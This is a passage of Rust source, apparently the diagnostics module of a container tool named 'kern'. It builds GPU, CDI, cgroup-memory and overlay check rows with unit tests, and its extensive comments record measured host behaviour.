                "driver {} and {nodes} device node(s) are here while /sys/class/drm shows no \
                 card: that is how it looks from INSIDE a container, and on any host whose /sys \
                 is restricted. --gpus names cards by their nodes, so it still works here: `kern \
                 box <name> --image <ref> --plan --gpus device=0` prints what it would bind.",
                grant.driver_version
            ),
        );
    }
    let note = crate::gpu::foreign_shape_short(root);
    if note.is_empty() && crate::localtls::in_the_macs_vm() {
        return mac_gpu_row();
    }
    if note.is_empty() {
        return R::ok(
            "gpu none: no DRM card on this host, so there is nothing for --gpus to hand over"
                .into(),
        );
    }
    // A WSL2 GPU THAT CAN BE GRANTED SAYS SO IN ITS TITLE, not only in the note: the title is the
    // line a reader scans, and "no vendor device node" alone read as "no GPU for kern" on the host
    // where `--gpus` now works.
    let title = match crate::gpu::wsl_grant(root) {
        Some(Ok(_)) => "gpu: a WSL2 GPU at /dev/dxg, which --gpus grants",
        _ => "gpu: this host has no DRM card and no vendor device node",
    };
    R::ok_note(title, &note)
}

/// The one thing a row must never do is imply a boundary it does not have, and that contract lives
/// in the words where `overclaims` and `pentest/pentest-gpu-claims.sh` can both hold it.
fn check_gpu() -> Vec<R> {
    let cards = crate::gpu::detect();
    let reserved = crate::gpu::reserved(std::path::Path::new("/"));
    let given = reserved.iter().map(|r| {
        R::ok(format!(
            "gpu {} ({}): {}",
            r.name,
            r.pci_address,
            crate::gpu::RESERVED
        ))
    });
    if cards.is_empty() {
        // "none" would be false with a card given to virtual machines.
        return if reserved.is_empty() {
            vec![no_card_row(std::path::Path::new("/"))]
        } else {
            given.collect()
        };
    }
    // RESOLVED ONCE for every row. The resolver walks the driver's libraries, so calling it per
    // card would multiply the only expensive part of this check by the number of cards.
    let caller = crate::gpu_grant::Caller::current();
    let grant = crate::gpu_grant::resolve().ok();
    let mut out: Vec<R> = cards
        .iter()
        .map(|g| gpu_row(g, grant.as_ref(), &caller))
        .collect();
    if let Some(g) = grant.as_ref() {
        out.extend(gpu_driver_rows(g));
    }
    out.extend(given);
    out
}

/// Whether a box's memory cap bounds GPU memory on a Jetson, from nvmap's `enable_page_pools`.
///
/// ⛔ MEASURED on a Jetson Orin Nano: with the pool on (the default), pages another process freed are
/// zeroed into it within about 30 s, and a box capped at 256 MiB then allocated and wrote 1 GiB of GPU
/// memory from it, charged to no cgroup. With `enable_page_pools=N` the same box was stopped every
/// time and an uncapped one still allocated. Only on a Jetson grant (`at_host_paths`), and only when
/// the switch reads `Y`: nothing to say anywhere else.
fn nvmap_pool_row(jetson: bool, enable_page_pools: Option<&str>) -> Option<R> {
    if !jetson || enable_page_pools.map(str::trim) != Some("Y") {
        return None;
    }
    Some(R::Warn(
        "gpu: a container's memory cap does not cover GPU memory: nvmap's page pool is on"
            .to_string(),
        "pages served from the pool are charged to no cgroup; as root, `echo N > \
         /sys/module/nvmap/parameters/enable_page_pools` (until reboot) makes them count"
            .to_string(),
    ))
}

/// The rows that belong to the DRIVER rather than to any one card: where the grant is read from,
/// and the one missing node whose absence has a single unambiguous cause.
///
/// `nvidia_uvm` IS THE ONLY CAUSE A CUDA CODE IDENTIFIES ON ITS OWN. Measured across the five
/// shapes: with every node present `cuInit` returns 0; without `nvidia-uvm` it returns **999**,
/// and 999 has no other cause. The neighbouring code, 100, does NOT distinguish "no `nvidiactl`"
/// from "no card", which is why this looks at the nodes itself instead of inferring them from what
/// CUDA said.
///
/// AND THE COMMAND IS NOT A FIXED STRING. The usual advice is `nvidia-modprobe`, which is NOT
/// installed on every host that has the driver (measured: it is absent on the host this was
/// written on). Telling a reader to run a program they do not have is a dead end dressed as a
/// remedy, so the row names the one that is actually there.
fn gpu_driver_rows(grant: &crate::gpu_grant::GpuGrant) -> Vec<R> {
    let mut out = Vec::new();
    let uvm = std::path::Path::new("/dev/nvidia-uvm").exists();
    // ⛔ NOT ON A JETSON, whose CUDA goes through `nvgpu` and has no `nvidia-uvm` at all: MEASURED on
    // a Jetson Orin Nano, this row said "CUDA fails with 999" on a host where `cuInit` returns 0, on
    // the host and in a box. A grant read from NVIDIA's CSV list is the Jetson shape.
    if !uvm && !grant.at_host_paths {
        let remedy = match first_command_on_path(&["nvidia-modprobe", "modprobe"]) {
            Some("nvidia-modprobe") => "run `nvidia-modprobe -u -c=0`".to_string(),
            Some(other) => format!("load it with `sudo {other} nvidia_uvm`"),
            None => "no nvidia-modprobe and no modprobe on PATH here, so load nvidia_uvm the way \
                     this host loads modules"
                .to_string(),
        };
        out.push(R::Warn(
            format!(
                "gpu /dev/nvidia-uvm is missing while driver {} is loaded: CUDA fails with 999",
                grant.driver_version
            ),
            remedy,
        ));
    }
    // A JETSON'S MEMORY CAPS AND ITS GPU, from the driver's own switch.
    if let Some(row) = nvmap_pool_row(
        grant.at_host_paths,
        std::fs::read_to_string("/sys/module/nvmap/parameters/enable_page_pools")
            .ok()
            .as_deref(),
    ) {
        out.push(row);
    }
    // WHERE THE ANSWER CAME FROM, so a reader who disagrees with the rows above knows which file
    // to look at. The CDI line is the `--device` spelling of the same cards, and saying it here is
    // what keeps a reader from concluding the two flags are two different grants.
    let (verdict, note) = gpu_source_row(std::path::Path::new("/"), grant.libraries.len());
    out.push(R::ok_note(&verdict, &note));
    out
}

/// Where the grant's answer came from, and whether `--device` can be used beside `--gpus`.
///
/// `root` IS A PARAMETER SO THE THREE ANSWERS CAN BE TESTED. Without one this read `/` and the
/// only way to exercise "a spec that is there and unreadable" would be to make the host's own
/// unreadable, which needs root and breaks the host for everything else.
///
/// THE SPEC IS READ, NOT COUNTED. This looked for a non-empty directory and then told the reader
/// that `--device` names the same cards as `--gpus`, which is a claim about a file it had never
/// opened. It is a documented failure of the runtime this feature is modelled on: the maintainers
/// of the NVIDIA container toolkit record that `nvidia-ctk cdi list` succeeds on specs podman then
/// refuses to load, so listing is not a validation step. The shapes that break it are real and
/// kern refuses all of them, which is exactly why doctor must not assert the opposite: a
/// `cdiVersion` newer than this build understands, an `additionalGids` the parser will not apply
/// blindly, a field from a toolkit release this one predates.
///
/// So the question is asked of the PARSER `--device` runs, and the row says what it answered.
fn gpu_source_row(root: &std::path::Path, libraries: usize) -> (String, String) {
    let specs = crate::cdi::find_specs(root, None);
    let dir = specs
        .first()
        .and_then(|p| p.parent())
        .map(|d| d.display().to_string());
    let usable = specs.iter().any(|p| {
        std::fs::read_to_string(p)
            .ok()
            .and_then(|t| crate::cdi::parse_spec(&t).ok())
            .is_some()
    });
    // THE KINDS THE SPECS DECLARE, read off their top-level `kind:` line. A spec for another device
    // is not a GPU spec this build failed to read: MEASURED on a Jetson Orin Nano, whose only spec is
    // `nvidia.com/pva` (its vision accelerator), and this row said "a CDI spec this build cannot
    // read" and sent the reader to `--gpus` as the workaround for a GPU spec that does not exist.
    let kinds: Vec<String> = specs
        .iter()
        .filter_map(|p| std::fs::read_to_string(p).ok())
        .filter_map(|t| {
            t.lines()
                .find_map(|l| l.strip_prefix("kind:"))
                .map(|k| k.trim().trim_matches('"').to_string())
        })
        .collect();
    if dir.is_some() && !kinds.is_empty() && !kinds.iter().any(|k| k == "nvidia.com/gpu") {
        return (
            // The variable part goes on the note line: MEASURED on that Jetson, the row with the
            // directory and the kinds in it was 130 characters, past what a terminal row holds.
            format!(
                "gpu source: /proc/driver/nvidia and {libraries} host libraries; no CDI spec for the GPU"
            ),
            format!(
                "the specs under {} are for {} only: --device nvidia.com/gpu=N has nothing to read \
                 here, --gpus is this GPU's spelling",
                dir.unwrap_or_default(),
                kinds.join(", ")
            ),
        );
    }
    match dir {
        Some(dir) if usable => (
            format!("gpu source: /proc/driver/nvidia, {libraries} host libraries, a CDI spec under {dir}"),
            // `--gpus device=N` AND NOT `--gpus N`, and the difference is the card that gets handed
            // over. A bare number is a COUNT in docker's grammar and this branch adopted it, so
            // `--gpus 1` is "one card" and resolves to the LOWEST index, while
            // `--device nvidia.com/gpu=1` is index 1. Measured on this host: `--gpus 1` gives
            // nvidia0 (0000:01:00.0) and `--device nvidia.com/gpu=1` gives nvidia1 (0000:06:00.0).
            // The note said they were the same, which is false for every value typable here, and an
            // operator following it withholds the card they meant to hand over and hands over the
            // other. The per-card rows above have always said `--gpus device=N`; only this line
            // disagreed with them.
            "--device nvidia.com/gpu=N and --gpus device=N name the same card; --gpus N alone is \
             a count of cards, not which one"
                .to_string(),
        ),
        // PRESENT AND UNREADABLE IS ITS OWN ANSWER, and the one a reader cannot work out alone:
        // the file is there, so "no CDI on this host" would be false, and `--device` will refuse
        // it, so "CDI works here" would be worse. The remedy is a spelling they already have.
        Some(dir) => (
            format!(
                "gpu source: /proc/driver/nvidia, {libraries} host libraries; cannot read the \
                 CDI spec in {dir}"
            ),
            "--device will refuse it, so use --gpus N; `kern box --device nvidia.com/gpu=0` names \
             the reason"
                .to_string(),
        ),
        None => (
            format!("gpu source: /proc/driver/nvidia and {libraries} of the host's own libraries"),
            "no CDI spec on this host, so --gpus N is the only spelling".to_string(),
        ),
    }
}

/// The first of `names` that exists on `PATH`, or `None` when none of them does.
///
/// Used so a remedy names a program the reader actually has. `PATH` is read from the environment
/// and a component that is not a directory simply never matches, which is the same answer the
/// shell would give.
fn first_command_on_path(names: &[&'static str]) -> Option<&'static str> {
    // `crate::global_env`, never `std::env::var_os`: the project forbids the latter because a test
    // build has to witness TEST_ENV_LOCK before reading the environment, and the lint is what keeps
    // a reader of PATH from racing a test that is setting it.
    let path = crate::global_env("PATH")?;
    for name in names {
        for dir in std::env::split_paths(&path) {
            if dir.join(name).is_file() {
                return Some(name);
            }
        }
    }
    None
}

/// The row for ONE GPU, as a pure function of the detected facts.
///
/// Split out from [`check_gpu`] so the assembled text can be tested against every combination of
/// tier, `dmem` controller and `/dev/kfd` without owning the hardware. The claim vocabulary is
/// checked on THIS string, not on the tier's claim alone, because the appendices below are the part
/// most likely to drift.
fn gpu_row(
    g: &crate::gpu::Gpu,
    grant: Option<&crate::gpu_grant::GpuGrant>,
    who: &crate::gpu_grant::Caller,
) -> R {
    let id = crate::gpu::describe_identity(g);
    // JOINED ON THE PCI ADDRESS, never on the number in the name. `card1` is `/dev/nvidia0` on
    // this host and `card0` is `/dev/nvidia1`: a row paired by number would tell a reader to run
    // `--gpus 1` for the card they are looking at and hand them the other one.
    let matched = grant.and_then(|gr| {
        let addr = g.pci_address.as_deref()?;
        gr.cards
            .iter()
            .find(|c| c.pci_address.as_deref() == Some(addr))
    });
    // A JETSON'S GPU IS NOT ON PCI and has no `/dev/nvidiaN`, so the join above finds nothing; it
    // is granted by `--gpus all` through the board's own path. MEASURED on an Orin (L4T R36.4): this
    // row said "no grant path, --gpus does not name this card" while `--gpus all` ran CUDA in a box
    // and in a sandbox. The display controller beside it (`drm`) is still not a GPU to grant.
    if matched.is_none()
        && g.pci_address.is_none()
        && g.driver.as_deref() == Some("nv_platform")
        && std::path::Path::new("/etc/nv_tegra_release").exists()
    {
        return R::ok_note(
            &format!("gpu {id}: the Jetson's integrated GPU, which --gpus all grants"),
            "it shares the board's RAM (`kern top` shows it as memory unified with RAM)",
        );
    }
    let Some(card) = matched else {
        // A card with no grant. Saying WHY keeps this from reading as a fault of the host: an AMD
        // card or a display core is not broken, it is outside what this build hands over.
        return R::ok_note(
            &format!("gpu {id}: no grant path, --gpus does not name this card"),
            "--gpus names the cards the NVIDIA driver lists; this one is not among them",
        );
    };
    let index = card.index;
    // THE BUS IN THE ROW, because the pairing above is right and looked wrong: on a host where the
    // kernel numbered the cards in the other order, `card0 ... device=1` read as a swap (asked by a
    // user looking at this very output). The address is what makes the pairing checkable.
    let id = match g.pci_address.as_deref() {
        Some(a) => format!("{id} {}", a.strip_prefix("0000:").unwrap_or(a)),
        None => id,
    };
    // THE SAME FUNCTION THE FLAG RUNS. `group_policy` is called over the nodes that would actually
    // be mounted, which is why a card whose display node is group-gated can still be reported as
    // grantable when the grant would not touch that node.
    let mut nodes: Vec<(std::path::PathBuf, crate::gpu_grant::NodeFacts)> =
        grant.map(|gr| gr.shared.clone()).unwrap_or_default();
    nodes.extend(card.nodes.iter().cloned());
    match crate::gpu_grant::group_policy(&nodes, who) {
        crate::gpu_grant::GroupPolicy::NotNeeded => R::ok_note(
            &format!("gpu {id}: --gpus device={index} gives this card to a container"),
            &format!(
                "{} nodes, none needing a group. A granted card is NOT a boundary against \
                 malicious code: the driver is shared",
                nodes.len()
            ),
        ),
        crate::gpu_grant::GroupPolicy::Needed { gids, nodes: gated } => R::Warn(
            format!(
                "gpu {id}: --gpus device={index} refused, {} of its nodes need a group",
                gated.len()
            ),
            // WHICH MAP, NOT "A BOX". This row said "a box carries no supplementary group" and
            // refused, and that is true of the ranged map only: a single-uid box keeps the caller's
            // whole inherited set, because the kernel wants `/proc/self/setgroups` at `deny` before
            // it will write that map and the clear is EPERM from then on. Measured 2026-11-11: a
            // `--no-uid-range` box READ a `syslog:adm 0640` host file that the default box was
            // denied. So on a headless host, where the nodes are commonly `root:video 0660`, the
            // flat sentence turned a card that one box shape can use into a refusal with no way
            // forward. The row names the lever and what it costs, and does not recommend it.
            format!(
                "those nodes need gid {}: {}. A default container drops the caller's groups, so \
                 it is refused; a single-uid container (`--no-uid-range`, or a host with no range \
                 in /etc/subuid) keeps them and reaches the nodes, at the price of keeping EVERY \
                 inherited group, which on a typical host also reaches the raw disk and any \
                 container runtime's socket",
                join_short(&gids.iter().map(u32::to_string).collect::<Vec<_>>()),
                join_paths(&gated)
            ),
        ),
        crate::gpu_grant::GroupPolicy::Unreachable { nodes: dead } => R::Warn(
            format!(
                "gpu {id}: --gpus device={index} refused, {} of its nodes cannot be opened",
                dead.len()
            ),
            format!(
                "not by your uid, not by an ACL, not by other: {}",
                join_paths(&dead)
            ),
        ),
    }
}

/// Join at most three names and say how many were left out.
///
/// A host with many gated nodes would otherwise push one row past the width every other row is
/// held to, and the reader needs the shape of the problem rather than its full inventory.
fn join_short(items: &[String]) -> String {
    match items.len() {
        0 => "none".to_string(),
        1..=3 => items.join(", "),
        n => format!("{} and {} more", items[..3].join(", "), n - 3),
    }
}

/// [`join_short`] over paths.
fn join_paths(paths: &[std::path::PathBuf]) -> String {
    join_short(
        &paths
            .iter()
            .map(|p| p.display().to_string())
            .collect::<Vec<_>>(),
    )
}

/// The GPU row on a Mac: the GPU is there and works for macOS programs, which boxes reach over the
/// network. Its own function so `every_doctor_row_fits_a_terminal` holds it to the bounds too.
fn mac_gpu_row() -> R {
    R::ok_note(
        "gpu: the Mac's GPU stays with macOS, outside kern's VM",
        "run the model on macOS (MLX, Ollama) and reach it from a container at host.kern.internal",
    )
}

/// The session row on a Mac (see the caller). Its own function for the same test.
fn mac_scope_row() -> R {
    R::ok_note(
        "the Mac's commands reach the VM over ssh",
        "a typed one pays a few ms to join the user manager; one with no terminal (scripts, agents, \
         SDKs) goes through kern's launcher",
    )
}

// ── helpers ──

fn read_int(path: &str) -> Option<i64> {
    std::fs::read_to_string(path).ok()?.trim().parse().ok()
}

/// Is `bin` on `PATH`? (No spawn - just a path probe.) Also read by `localtls`, which looks for a
/// Chrome-family browser before making its certificate store.
pub(crate) fn which(bin: &str) -> bool {
    crate::global_env("PATH")
        .map(|p| std::env::split_paths(&p).any(|d| d.join(bin).exists()))
        .unwrap_or(false)
}

#[cfg(test)]
mod tests {
    #[test]
    fn the_browser_check_warns_only_where_the_profile_is_missing() {
        assert!(matches!(
            super::browser_check(Some(1), Some("unconfined")),
            super::R::Warn(..)
        ));
        assert!(!matches!(
            super::browser_check(Some(1), Some("kern (unconfined)")),
            super::R::Warn(..)
        ));
        assert!(!matches!(
            super::browser_check(Some(0), None),
            super::R::Warn(..)
        ));
        assert!(!matches!(
            super::browser_check(None, None),
            super::R::Warn(..)
        ));
    }

    #[test]
    fn the_browser_line_says_when_the_profile_is_needed() {
        let need = super::browser_verdict(Some(1), Some("unconfined\n"), true);
        assert!(
            need.starts_with("kern browser needs kern's AppArmor profile"),
            "{need}"
        );
        let none = super::browser_verdict(Some(1), None, true);
        assert!(none.contains("AppArmor profile"), "{none}");
        let under = super::browser_verdict(Some(1), Some("kern (unconfined)\n"), true);
        assert!(under.starts_with("ready"), "{under}");
        let off = super::browser_verdict(Some(0), Some("unconfined"), true);
        assert!(off.starts_with("ready") && !off.contains("pasta"), "{off}");
        let nonet = super::browser_verdict(None, None, false);
        assert!(nonet.starts_with("ready") && nonet.contains("pasta (passt) is not installed"));
    }

    /// The build date is read off every way a pasta says it, and a commit hash is not taken for one.
    #[test]
    fn a_pasta_build_date_is_read_off_its_version() {
        use super::pasta_build_date as d;
        assert_eq!(
            d("pasta 2026_10_02.cba3570-22-g885c39e"),
            Some((2026, 10, 2))
        );
        assert_eq!(d("0.0~git20240220.1e6f92b-1"), Some((2024, 2, 20)));
        assert_eq!(d("0^20250217.ga1e48a0-1.fc41"), Some((2025, 2, 17)));
        assert_eq!(d("passt 2025_02_17.a1e48a0-1"), Some((2025, 2, 17)));
        assert_eq!(d("pasta unknown version"), None);
        assert_eq!(
            d("0.0~git.20240220"),
            None,
            "the digits must follow `git` or `^`"
        );
        assert_eq!(d("abc 20240220"), None);
    }

    /// The verdict: a fixed pasta is fine with or without the rules; an older or undated one is
    /// fine with them, and a warning without them, since a closed port then hangs.
    #[test]
    fn the_pasta_verdict_follows_its_date_and_the_rules() {
        use super::pasta_verdict as v;
        let new = Some((2026, 10, 2));
        let old = Some((2024, 2, 20));
        assert!(v(new, true).0 && v(new, false).0);
        let (ok, msg, note) = v(old, true);
        assert!(ok && msg.contains("2024-02-20") && note.contains("passt.top"));
        assert!(!v(old, false).0);
        assert!(!v(None, false).0 && v(None, true).0);
        assert!(
            v(Some((2025, 2, 3)), false).0,
            "the day of the fix is fixed"
        );
    }

    /// Interop is off only when `[interop]` says so; WSL's default is on.
    #[test]
    fn wsl_interop_is_off_only_when_the_interop_section_says_so() {
        let off = "[boot]\nsystemd=false\n[interop]\nappendWindowsPath=false\nenabled=false\n";
        let on_default = "[interop]\nappendWindowsPath=false\n";
        let elsewhere = "[interop]\nappendWindowsPath=false\n[other]\nenabled=false\n";
        assert!(matches!(super::interop_verdict(off), super::R::Ok(..)));
        assert!(matches!(
            super::interop_verdict(on_default),
            super::R::Warn(..)
        ));
        assert!(matches!(
            super::interop_verdict(elsewhere),
            super::R::Warn(..)
        ));
        assert!(matches!(super::interop_verdict(""), super::R::Warn(..)));
    }

    /// The two mounts WSL2 gives `C:\`, as /proc/self/mountinfo tails them.
    #[test]
    fn a_wsl_drive_is_judged_by_metadata_and_its_owner() {
        let drvfs_root = "9p C:\\ rw,dirsync,aname=drvfs;path=C:\\;uid=0;gid=0;symlinkroot=/mnt/,mmap,access=client";
        let drvfs_mine = "9p C:\\ rw,dirsync,aname=drvfs;path=C:\\;uid=1000;gid=1000;metadata;umask=22;symlinkroot=/mnt/,mmap";
        assert!(matches!(
            super::drive_verdict(drvfs_root, 1000),
            super::R::Warn(..)
        ));
        assert!(matches!(
            super::drive_verdict(drvfs_mine, 1000),
            super::R::Ok(..)
        ));
        // The user's own mount but not theirs: still a warning.
        assert!(matches!(
            super::drive_verdict(drvfs_mine, 1001),
            super::R::Warn(..)
        ));
    }

    #[test]
    fn the_verdict_tally_inflects_and_omits_a_zero() {
        use super::tally;
        // This host: 17 green, one missing sshfs, no blocker. It is the only shape a run here can
        // produce, which is why the rest are asserted rather than eyeballed.
        assert_eq!(tally(17, 1, 0), "17 ok, 1 warning");
        // A clean host. `0 warnings` said nothing and was most of the line.
        assert_eq!(tally(18, 0, 0), "18 ok");
        assert_eq!(tally(15, 3, 0), "15 ok, 3 warnings");
        // Blockers lead, because they are what stops the reader from running a box at all.
        assert_eq!(tally(12, 0, 1), "1 blocker, 12 ok");
        assert_eq!(tally(11, 2, 3), "3 blockers, 11 ok, 2 warnings");
        // Nothing probed at all is not a sentence about warnings.
        assert_eq!(tally(0, 0, 0), "0 ok");
        for (o, w, f) in [(17, 1, 0), (18, 0, 0), (11, 2, 3), (0, 0, 0)] {
            assert!(
                !tally(o, w, f).contains("(s)"),
                "the verdict line inflects, it does not parenthesise"
            );
        }
    }

    /// EVERY NEGATIVE MEMORY-CAP ROW MUST NAME THE DIRECTORY IT PROBED.
    ///
    /// A later pass refused a release on this. doctor printed that a `--memory` write
    /// "silently never bites", and on the same host a `--memory 64m` box exited 137 through `exec`.
    /// The sentence named no cgroup and their box's PID 1 sat in `0::/`, so nothing in the output
    /// said whether the two statements were even about the same directory - and the verdict could
    /// not be checked against `/proc/<pid1>/cgroup`, the one file that settles it.
    ///
    /// THIS USED TO READ THE SOURCE, because the rows were built inline in `check_cgroup` and this
    /// host answers `Enforced`, so none of the negative arms could be rendered to look at. Now that
    /// [`no_user_manager_verdict`] is a pure function they can be, and the check moved to the text a
    /// reader actually sees: a source check passes on a `format!` that interpolates the phrase into
    /// a field nothing prints.
    ///
    /// The path may be on either line of the row. It is on the second one for the two arms that
    /// carried it in the verdict, where it cost 255 characters on one line.
    /// THE `memory.high` ROW: present only when there is something to say, and then it says what
    /// bites first, which cgroup carries it, and the command that lifts it. Rendered by construction
    /// because the host this was written on has no such limit (the Jetson that had one is where the
    /// defect was measured).
    #[test]
    fn the_memory_high_row_names_what_bites_where_and_how_to_lift_it() {
        assert!(
            outer_memory_high_verdict(None).is_none(),
            "a host with no memory.high above its boxes got a row: healthy hosts must stay quiet"
        );
        let o = kern_isolation::OuterMemoryHigh {
            dir: std::path::PathBuf::from(
                "/sys/fs/cgroup/user.slice/user-1000.slice/user@1000.service/kern.slice",
            ),
            high: 80 * 1024 * 1024,
            ceiling: Some(512 * 1024 * 1024),
        };
        let row = outer_memory_high_verdict(Some(&o)).expect("a row when a limit is found");
        assert!(
            matches!(row, R::Warn(..)),
            "a limit that stalls boxes is a warning"
        );
        let text = row.text();
        for must in [
            "past 80M they are throttled, not OOM-killed",
            "/user.slice/user-1000.slice/user@1000.service/kern.slice",
            "systemctl --user set-property kern.slice MemoryHigh=infinity",
        ] {
            assert!(text.contains(must), "the row lacks {must:?}: {text}");
        }
    }

    /// A scope the boxes never enter caps nothing: the row says the boxes run uncapped and carries
    /// the runtime's own reason, never "caps enforced". MEASURED on WSL2 on 2026-11-18: doctor said
    /// enforced while a `--memory 64m` box read `memory.max=max`.
    #[test]
    fn a_scope_the_boxes_never_take_is_reported_as_uncapped() {
        use kern_isolation::MemoryCapState;
        let why =
            "`XDG_RUNTIME_DIR` points at `/tmp/x` while the user manager is at `/run/user/1000`";
        let row = no_user_manager_verdict(MemoryCapState::EnforcedOnScope, "probed: x", why);
        assert!(matches!(row, R::Warn(..)), "not a warning: {}", row.text());
        let text = row.text();
        assert!(text.contains("UNCAPPED"), "{text}");
        assert!(
            text.contains(why),
            "the runtime's reason is missing: {text}"
        );
        assert!(
            !text.contains("caps enforced"),
            "the row still claims caps: {text}"
        );
        // And the two denials carry the reason too, so the remedy is printed where it applies.
        for st in [MemoryCapState::PresentNotDelegated, MemoryCapState::Absent] {
            let t = no_user_manager_verdict(st, "probed: x", why).text();
            assert!(t.contains(why), "{st:?} lacks the reason: {t}");
        }
    }

    #[test]
    fn a_row_that_denies_a_memory_cap_names_the_cgroup_it_probed() {
        use kern_isolation::MemoryCapState;
        const SITES: &str = "probed a child of: /sys/fs/cgroup/user.slice/user-1000.slice";
        for st in [MemoryCapState::PresentNotDelegated, MemoryCapState::Absent] {
            let row = no_user_manager_verdict(st, SITES, "no manager").text();
            assert!(
                row.contains(SITES),
                "a row saying a cap does not bind names no cgroup, so a later pass cannot \
                 check it against /proc/<pid1>/cgroup: {row}"
            );
        }
        // POSITIVE CONTROL: the assertion must be capable of failing. A verdict that is NOT a denial
        // has no reason to carry the phrase, and if every row did, the loop above proves nothing.
        let fine = no_user_manager_verdict(MemoryCapState::Enforced, SITES, "no manager").text();
        assert!(
            !fine.contains(SITES),
            "the ENFORCED row carries the probed path too: {fine}"
        );

        // The third denial is still built inline, in the branch this host cannot reach either, so it
        // keeps the source check until that arm is a pure function as well.
        let src = include_str!("doctor.rs");
        let d = "does not bind on a container";
        let at = src
            .find(d)
            .unwrap_or_else(|| panic!("no memory-cap row says {d:?} any more - update this test"));
        // FORWARD, to the end of THIS `R::Warn(` call, not backward to the nearest `format!`. The
        // backward form broke the moment the phrase moved from the verdict into the hint, which is
        // exactly the edit that made this row fit a terminal: it then read the PREVIOUS row's
        // `format!` and reported a defect in a row that was correct.
        let start = src[..at]
            .rfind("R::Warn(")
            .expect("a denial row must be an R::Warn");
        let end = src[at..].find("\n        }").map_or(src.len(), |o| at + o);
        assert!(
            src[start..end].contains("memory_probe_sites_phrase()"),
            "the row saying {d:?} states a cap does not bind without naming the cgroup it probed"
        );
    }

    /// A row must not tell the reader to add what the same row reports is already there.
    ///
    /// MEASURED inside `unshare -Ur`, 10/10 runs before the fix: "user manager delegates: cpuset cpu
    /// io memory pids. `--memory` won't be enforced … Enable it: … Delegate=memory pids cpu cpuset,
    /// then reboot". A reader who follows that reboots for nothing and comes back to the same
    /// warning. The pure function is the testable half; the row around it reads the real host.
    #[test]
    fn the_row_does_not_recommend_a_delegation_it_just_reported_as_present() {
        let present: Vec<String> = ["cpuset", "cpu", "io", "memory", "pids"]
            .iter()
            .map(|s| (*s).to_string())
            .collect();
        let step = super::memory_delegation_next_step(&present);
        assert!(
            !step.contains("Delegate=memory"),
            "the step recommends delegation the manager already grants: {step}"
        );
        assert!(
            step.contains("not the missing step"),
            "it must say WHERE the cause is instead, or the row ends with no next step: {step}"
        );
        // THE OTHER HALF, which is what makes the assertion above capable of failing: with `memory`
        // absent the delegation line IS the actionable step and must still be there in full.
        for absent in [Vec::new(), vec!["cpu".to_string(), "pids".to_string()]] {
            let step = super::memory_delegation_next_step(&absent);
            assert!(
                step.contains("Delegate=memory pids cpu cpuset"),
                "with {absent:?} delegated, the fix IS the delegation line: {step}"
            );
            assert!(
                !step.contains("not the missing step"),
                "it must not deny the remedy it is about to give: {step}"
            );
        }
    }

    /// The phrase must name REAL, absolute cgroup paths - not an empty parenthesis.
    ///
    /// [`memory_probe_sites_phrase`] resolves its paths through
    /// `kern_isolation::memory_cap_probe_sites`, the same call the probe uses, so this also pins that
    /// the two cannot drift apart into naming a directory no cap is ever written to.
    #[test]
    fn the_probed_sites_are_named_as_absolute_cgroup_paths() {
        let phrase = super::memory_probe_sites_phrase();
        if phrase == "no cap target could be resolved" {
            return; // Honest on a host with no v2 cgroup at all; nothing to name.
        }
        assert!(phrase.starts_with("probed a child of: "), "got {phrase:?}");
        for p in phrase.trim_start_matches("probed a child of: ").split(", ") {
            assert!(
                p.starts_with("/sys/fs/cgroup"),
                "a named site must be a cgroupfs path, got {p:?}"
            );
        }
    }

    /// THE ROW MUST NOT SAY `available` FOR A MOUNT THAT WAS REFUSED.
    ///
    /// Every non-zero exit collapsed into one `None`, which `check_overlay` matched with `_ =>` and
    /// reported as `overlayfs: available`. A field report saw that tick and, minutes later,
    /// `[flat · unprivileged overlay unavailable]` from a build on the same host.
    #[test]
    fn a_refused_mount_is_never_reported_as_available() {
        assert!(
            matches!(exit_verdict(3), Some(OverlayProbe::Refused)),
            "a refused mount is the one answer the build acts on"
        );
        assert!(matches!(exit_verdict(1), Some(OverlayProbe::NoUserns)));
        // NOT A VERDICT. The child never reached the mount, so neither answer is a fact.
        assert!(matches!(exit_verdict(2), Some(OverlayProbe::Unknown)));
        assert!(matches!(exit_verdict(99), Some(OverlayProbe::Unknown)));
        // A clean exit defers to the timings the child wrote.
        assert!(exit_verdict(0).is_none());
    }

    /// THE CODES THIS MAPS ARE THE CODES THE CHILD WRITES.
    ///
    /// `exit_verdict` is keyed on numbers chosen a few dozen lines away, inside the forked child.
    /// Renumbering one there and not here would leave the mapping compiling, running, and silently
    /// wrong - a refused mount reported as `Unknown`, which is the shape of the defect this whole
    /// row exists to remove. The two ends are held together by reading the source.
    #[test]
    fn the_exit_codes_this_maps_are_the_ones_the_child_writes() {
        const SRC: &str = include_str!("doctor.rs");
        let start = SRC
            .find("fn overlay_probe() -> OverlayProbe {")
            .expect("the probe must exist");
        let end = SRC[start..]
            .find("\nfn ")
            .map(|i| start + i)
            .unwrap_or(SRC.len());
        let body = &SRC[start..end];

        let mut codes: Vec<i32> = Vec::new();
        let mut rest = body;
        while let Some(i) = rest.find("_exit(") {
            rest = &rest[i + "_exit(".len()..];
            let num: String = rest.chars().take_while(char::is_ascii_digit).collect();
            if let Ok(n) = num.parse::<i32>() {
                if !codes.contains(&n) {
                    codes.push(n);
                }
            }
        }
        assert!(
            codes.len() >= 4,
            "expected the child's four exit codes, found {codes:?} - the probe changed shape and \
             this check stopped reading it, which would leave it green by absence"
        );
        for c in [0, 1, 2, 3] {
            assert!(
                codes.contains(&c),
                "the child no longer exits {c}, so `exit_verdict` maps a code nobody writes: {codes:?}"
            );
        }
        // And every code the child DOES write must be one this mapping names, or a real failure
        // mode arrives as `Unknown` and the row says nothing useful about it.
        for c in codes {
            if c == 0 {
                continue;
            }
            assert!(
                !matches!(exit_verdict(c), Some(OverlayProbe::Unknown)) || c == 2,
                "the child exits {c} and `exit_verdict` has no name for it"
            );
        }
    }

    use super::*;
    use crate::gpu::{overclaims, Gpu, Vendor};

    impl R {
        /// Everything this row will print, message and hint together. Tests assert on the whole of
        /// it: a claim moved from the message into the hint is still a claim on screen.
        fn text(&self) -> String {
            match self {
                R::Ok(m, h) | R::Warn(m, h) | R::Fail(m, h) => format!("{m} {h}"),
            }
        }
    }

    /// A DRM card with a chosen PCI address, so a test can decide whether it pairs with a grant.
    fn fake(card: &str, addr: Option<&str>) -> Gpu {
        Gpu {
            card: card.into(),
            vendor: Vendor::Nvidia,
            device_id: Some(0x2d04),
            driver: Some("nvidia".into()),
            pci_address: addr.map(str::to_string),
        }
    }

    /// A node every caller can open READ-WRITE: `other` carries both bits, so the group question
